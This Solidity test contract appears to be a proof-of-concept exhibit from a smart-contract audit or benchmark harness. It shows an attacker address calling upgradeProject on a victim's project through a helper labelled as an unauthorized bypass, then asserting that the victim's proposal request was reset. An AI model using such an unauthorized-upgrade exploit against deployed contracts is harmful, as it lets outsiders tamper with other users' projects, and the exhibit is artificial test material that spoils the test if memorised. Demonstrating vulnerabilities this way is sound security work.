// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_490_L09_r1 is ExhibitHarness {
    address internal victim = address(0xB0B);
    address internal attacker = address(0xBAD);

    function _setupVictimProject() internal returns (bytes32 pid) {
        pid = projectId;
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "serverURL");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(victim);
        _attacker(attacker);

        bytes32 pid = _setupVictimProject();

        (, bytes32 reqBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(reqBefore != bytes32(0), "proposal request not set");

        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        bool ok = _bypass("unauthorizedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 reqAfter,) = blueprint.getProjectInfo(pid);
        assertEq(reqAfter, bytes32(0), "requestProposalID not reset");
    }
}
